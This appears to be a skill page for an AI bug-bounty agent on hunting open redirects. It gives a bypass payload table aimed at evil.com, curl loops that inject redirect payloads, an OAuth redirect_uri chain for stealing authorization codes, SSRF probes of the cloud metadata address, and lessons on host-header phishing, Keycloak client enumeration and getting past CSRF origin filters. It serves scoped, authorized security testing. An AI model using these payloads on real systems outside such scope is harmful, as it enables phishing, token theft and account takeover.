---
name: hunt_open_redirect
description: Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, me...
---

> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

# HUNT-OPEN-REDIRECT — Open Redirect

## Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri contains open redirect on trusted domain → auth code sent to attacker → ATO
- **Open redirect → phishing** — users trust the URL because it starts with target.com
- **Open redirect → SSRF escalation** — if redirect followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session

---

## Attack Surface Signals

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
/logout?returnTo=
/login?next=
/sso?callback=
```

---

## Bypass Table

| Technique | Payload |
|-----------|---------|
| Basic | `https://evil.com` |
| Protocol relative | `//evil.com` |
| Backslash bypass | `/\\evil.com` |
| At-sign confusion | `https://target.com@evil.com` |
| Double slash | `//evil.com/%2F..` |
| URL encoding | `%2Fevil.com` |
| Null byte | `evil.com%00target.com` |
| Whitespace | `evil.com%09` or `%20` |
| JavaScript URI | `javascript:window.location='https://evil.com'` |
| Data URI | `data:text/html,<script>window.location='https://evil.com'</script>` |
| Subdomain | `https://target.com.evil.com` |
| Fragment | `https://evil.com#.target.com` |

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Redirect Parameters
```bash
# Extract all redirect candidates from crawl
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
wc -l recon/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```

### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### Phase 3b — DOM-based open redirect (client-side sink)
Server-side `Location:` grepping misses redirects that happen purely in JS. Source (`location.hash`/`location.search`/`document.referrer`) assigned to a navigation sink.
```bash
grep -rEn "location *=|location\.(href|assign|replace)\(|window\.open\(" recon/$TARGET/ --include="*.js" \
  | grep -iE "location\.(hash|search)|URLSearchParams|getParameter|referrer"
# Confirm in a browser (curl can't): open  https://$TARGET/page#https://evil.com  (or ?url=...)
# Common shape:  var u=new URLSearchParams(location.search).get('url'); location=u;
```
(PortSwigger: DOM-based open redirection.)

### Phase 4 — OAuth Chain Test
```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

## Automation
```bash
# openredirex
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p evil.com

# nuclei
nuclei -u https://$TARGET -t redirect/ -severity medium,high

# gf + qsreplace
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

## Chain Table

| Open redirect finding | Chain to | Impact |
|----------------------|----------|--------|
| Any open redirect | OAuth redirect_uri bypass | Auth code theft → ATO |
| Any open redirect | Phishing URL with target domain | Social engineering |
| Server-side redirect | SSRF via followed redirect | Internal service access |
| Logout redirect | Session fixation | Force login with known session |

---

## Validation

✅ Location header in response points to evil.com (your controlled domain)
✅ Browser follows redirect to attacker-controlled page

**Severity:**
- Redirect alone: Low (most programs)
- Chains to OAuth code theft → ATO: High/Critical
- Chains to phishing with brand name: Low-Medium
- Server-side → SSRF: High

---

## Estate-wide lessons (2026-11-29) — the host-header form, and the login-page distinction

**THE HOST-HEADER FORM OF AN OPEN REDIRECT IS NOT HARDER TO FIND THAN THE `?url=` FORM — AND IT
IS FAR MORE DANGEROUS, BECAUSE THE TARGET IS A LOGIN PAGE.**

**WHEN AN APPLICATION BUILDS A REDIRECT TARGET FROM A CLIENT-SUPPLIED HOST HEADER**
(`X-Forwarded-Host`, `X-Host`, `Forwarded: host=`, `X-Original-Host`, `X-Forwarded-Server`),
**THE CLIENT CHOOSES WHERE THE BROWSER GOES.**  **IF THE REDIRECT TARGET IS THE APPLICATION'S OWN
LOGIN PATH, THAT IS A PHISHING PRIMITIVE — THE VICTIM CLICKS A TELEKOM URL AND ENDS UP ON THE
ATTACKER'S HOST, TYPING THEIR TELEKOM CREDENTIALS INTO THE ATTACKER'S COPY OF THE FORM.**

**THE PROOF THAT THE HOST PORTION IS THE CLIENT-SUPPLIED PART: THE APPLICATION'S OWN PORT IS
STILL IN THE URL.**  An application that builds `scheme://<host>:<its own port><path>` leaves the
port alone — so **a changed host with an unchanged port can only mean the host was the client's.**
**And the scheme half is the same defect: `X-Forwarded-Proto: http` downgrades a redirect to
cleartext.**

**THREE FALSE POSITIVES, THREE RULES:**
  1. **A PAGE THAT DUMPS THE REQUEST HEADERS** (a debug page, an error page that echoes the
     request as JSON) reflects the marker and proves nothing.  **THE MARKER MUST BE THE HOST OF
     A URL** — `http://MARK`, `https://MARK`, `//MARK`, `host=MARK`.  **An attribute-or-parameter
     pattern matches the header dump and MANUFACTURES A FINDING.**
  2. **A PAGE THAT ALREADY CONTAINS THE STRING** — **the control** (the same request with no
     header) must not contain the marker.
  3. **A SIGNAL THAT REPRODUCES ONCE** — **two distinct markers**, and both must be followed.

**AND MARK WITH AN RFC 2606 `.invalid` NAME** — it can never resolve, so **nothing is ever sent to
a third party**, and the `Location` header alone proves the defect.

**AND CHECK THE BODY FOR A SECOND DELIVERY MECHANISM** — a `<meta http-equiv="refresh">` to the
attacker's host survives a client that ignores `Location`, so **a fix that patches only the
`Location` leaves the meta refresh live.**

**AND READ THE FAMILY.**  The defect is usually per-application, so the siblings must be probed
too — **and the ones that do NOT carry it are recorded, so the boundary of the finding is known
rather than assumed.**

<!-- 2026-12 P1-PHASE PART-6 LESSONS -->

## The P1-phase lessons, part 6 (2026-12-01) -- the redirect_uri validation, the cross-client control, and the harness that must be able to say "unvalidated"

**The control must be a DIFFERENT CLIENT ON THE SAME ENDPOINT.** A `200` login page is what a
VALID request also produces, so one request against the subject proves nothing. The control is the
same realm, the same server, the same endpoint, the same request shape -- **only the `client_id`
changes** -- and it is a client whose registered URI you know: the built-in `account` client
**refuses** a bogus URI with a `400 "Invalid parameter: redirect_uri"`, while the subject client
**accepts** it. **And the control needs its own control**: the same `account` client with **its own**
registered URI must return the login page, or the `400` could be a broken probe.

**A permissive answer is only a finding when a near-identical request to a near-identical object is
refused.** The same shape as the existence control for a file read and the null control for an
injection pair. **One control, three classes.**

**A redirect-following client turns a `302` into a silent void.** `urllib.request.urlopen` follows
redirects by default, so a `302` to a host that does not resolve surfaces as **status 0** -- which
reads as "the endpoint is broken" and is really "your client followed the redirect" -- and the
request **leaves for the target**, which may be out of scope. Use an opener that refuses to follow:
`redirect_request` returns `None`. **Then every 3xx is data**: the `Location` is read and never
traversed, and **a `302` is a finding-shaped answer -- the redirect target is the payload.**

**The error text is not always in the body.** A `302` has an EMPTY body, so the message lives in the
`Location` header (`error_description=Missing+parameter%3A+code_challenge_method`). Search
`body + location`. And when the body is an HTML error page, **extract the message from the RENDERED
TEXT** -- a themed page puts it in a `<p>`, an attribute or a `<title>`, and the German theme says
*"Ungültiger Parameter: redirect_uri"* where the English one says *"Invalid parameter:
redirect_uri"*.

**The same page has different markers on different realms.** `passkeys.ftl` in one theme,
`kc-form-login` in another, `id="username"` in a third -- a detector that checks ONE marker
produces a false negative on a sibling realm, which reads exactly like "that one is fine". Detect
with several.

**A zero-printing harness must be proven able to print the positive.** "0 unvalidated clients" is
worthless until the same harness says the opposite on a case where the answer is KNOWN -- here
another report's already-filed finding: a second client, on the same identity provider, in a sibling
realm, already proved to accept any `redirect_uri`. **Every zero a harness prints must be backed by
a run of the same harness on a known-positive.**

**A token endpoint is a client-existence oracle, so a fixed list becomes an inventory.** A Keycloak
token endpoint answers `invalid_client` (the client does not exist), `unauthorized_client` (it
exists, the grant is not allowed) or `invalid_grant` (it exists and the grant ran). So a **fixed
list** of candidate client ids becomes a real client inventory without admin access -- and only the
clients that pass the existence test need the second, more expensive probe.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-6-lessons.md` in this skill folder. The ids:

`L-CROSSCLIENTCONTROL`, `L-LOGINPAGEISNOTVERDICT`, `L-NOREDIRECT`, `L-ERRLOCATION`, `L-THEMEDETECT`, `L-POSITIVECONTROL`, `L-TOKENASEXISTENCEORACLE`

<!-- 2026-12 P1-PHASE PART-7 LESSONS -->

## The P1-phase lessons, part 7 (2026-12-01) -- the two-stage session, the rate limiter as a state changer, and the app's own CSRF flow

**A `200` on the session route is not an authenticated session.** A login that answers `204` and
sets a cookie may only set a **validation session** (user id only) while every data route still
answers `401`. **Read the session-s own flags** (`is_authenticated`, `is_registered`, `role`,
`scope`) -- **not the status code** -- and **read the cookie names**, because they are the
architecture in one line.

**A `429` in one half of a pair voids the pair.** A differential measured across a server-state
change is not a differential: the first request answers `204`, the rate limiter fires, the second
answers `429` -- and the `429` reads exactly like "this address does not exist". **Measure the
limiter first, space the pair inside its window, INTERLEAVE it (A, B, A, B), and repeat it.** When
the window is longer than your time, the honest answer is a **VOID, not a negative**.

**The rate limiter tells you its own window.** A `429` with a `Retry-After: 504` is a measurement:
the limit is seven failed logins and an eight-minute window. And the decider for "is this endpoint
rate-limited?" is **the `429` itself** -- a lockout is a `401` with a lockout message and is a
DIFFERENT (and better) control. **The reportable defect is an endpoint with NO limit at all.**

**The app's own CSRF helper is the way past a global origin filter.** A filter that answers `403`
on EVERY `POST` proves nothing about the route. The application always ships its own way through:
**fetch the CSRF token, keep the cookies, send the token header and the `Origin`** -- and carry
**the same POST without the token** as the control.

**A bundle-s "parameters" are often a library-s option names** -- `html:` in select2 is a render
callback, `html`/`url` in DOMPurify are its configuration. **A candidate parameter counts only when
it is tied to a request construction.**

**An empty body to a REGISTRATION endpoint cannot create anything**, and its rejection names the
schema -- a free oracle. **And the registration route-s own payload is in the bundle**: read it,
do not guess it. **A field the client deliberately DROPS (here `affiliation`) is a field the server
must DERIVE** -- and that is where a mass-assignment test belongs.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-7-lessons.md` in this skill folder. The ids:

`L-VALIDATIONSESSION`, `L-RATELIMITSTATE`, `L-RETRYAHEADER`, `L-RATELIMITDECIDER`, `L-APPCSREFFLOW`, `L-LIBPARAM`, `L-EMPTYBODYWRITE`
